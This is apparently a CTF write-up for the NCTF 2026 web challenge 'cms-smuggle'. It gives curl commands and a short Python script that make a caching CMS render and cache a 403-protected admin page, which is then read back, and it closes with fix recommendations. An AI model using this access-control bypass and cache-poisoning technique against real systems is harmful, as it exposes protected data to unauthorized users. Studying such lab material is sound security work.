---
title: "NCTF 2026: cms-smuggle (internal-render cache poisoning)"
description: "Having the server render a forbidden page itself, caching it, then reading it back."
date: 2026-11-30 12:00:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web (500 pts) |
| **Flag** | `NCTF{9e54a40418ffda2f92fb5e7e}` |
| **Solved By** | **5KY11D01** |

---

![cms-smuggle: overview](/assets/img/posts/nctf/nctf-cms-smuggle-01-brief.svg){: .shadow .rounded-10 }


### cms-smuggle write-up

"NovaCMS" caches each page by path. Raw content batches are pushed to the backend via `/ingest`, then read back from the cache via `/page?p=<path>`. The admin page `/admin/flag` returns 403. The idea: make `/ingest` render `/admin/flag` internally (bypassing the 403), cache it, then read it back through `/page`.

> The instance URL below is per-player and ephemeral.
{: .prompt-info }

#### Reconnaissance

```bash
base=https://lvsiq4anefpmo35r.t.ctf.tg
curl -s -i "$base/admin/flag" | head -4   # 403 {"error":"admin only"}
curl -s -X POST "$base/ingest" --data-binary $'POST /ingest\ncontent=hi\n'
# {"cache_poisoned":[],"ingested":true}
curl -s "$base/page?p=/"                   # {"cached":null,"path":"/"}
```

`/ingest` returns a `cache_poisoned` list of cached paths. The goal: get `/admin/flag` into that list, then read `/page?p=/admin/flag`.

#### Finding the batch format

Classic HTTP request smuggling (Content-Length / Transfer-Encoding tricks) did reach the backend, but the 403 still applied, so the bypass is not at the transport layer. The `/ingest` parser instead reads the body line by line and recognizes a special `SMUGGLED GET <path>` directive, treated as a **trusted pipelined pseudo-request**: the backend renders that path **internally** (skipping the `/admin` 403 filter) and caches the result.

```bash
curl -s -X POST "$base/ingest" --data-binary $'SMUGGLED GET /admin/flag\n'
# {"cache_poisoned":["/admin/flag"],"ingested":true}
```

#### Read the cache

`/page` reads the cache, and since we do not go through `/admin/...`, there is no 403:

```bash
curl -s "$base/page?p=/admin/flag"
# {"cached":"NCTF{9e54a40418ffda2f92fb5e7e}","path":"/admin/flag"}
```

**Flag:** `NCTF{9e54a40418ffda2f92fb5e7e}`

Full exploit:

```python
import urllib.request
BASE = "https://lvsiq4anefpmo35r.t.ctf.tg"
urllib.request.urlopen(urllib.request.Request(
    BASE + "/ingest", data=b"SMUGGLED GET /admin/flag\n", method="POST"), timeout=20).read()
print(urllib.request.urlopen(BASE + "/page?p=/admin/flag", timeout=20).read().decode())
```

#### The logic and the flaws

A **trust confusion between internal rendering and external access control**. The `SMUGGLED GET <path>` directive triggers a "trusted" internal render that short-circuits the `403` on `/admin/flag` (the filter applies only to the exposed HTTP route, not to the internal render). The result is cached under `/admin/flag`, and `/page?p=<path>` reads the cache **with no access control**, so the protected content comes back out. It is cache poisoning: protected content placed in a slot we are allowed to read.

#### How to fix every flaw

- **Remove the trusted internal-render directive.** User input must never trigger a render that ignores access control; if internal rendering is needed, it must reapply the same authorization as the public route.
- **Enforce access control at the resource level**, not the URL level, so `/page?p=/admin/flag` is also denied to non-admins.
- **Never cache a sensitive response under a publicly readable key.** Segment the cache by identity/role (include the authorization context in the cache key).
- **Strictly validate `/ingest` input:** reject any path under `/admin`, do not interpret the body as pseudo-requests, and treat the batch as plain data.


![cms-smuggle: exploit run](/assets/img/posts/nctf/nctf-cms-smuggle-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
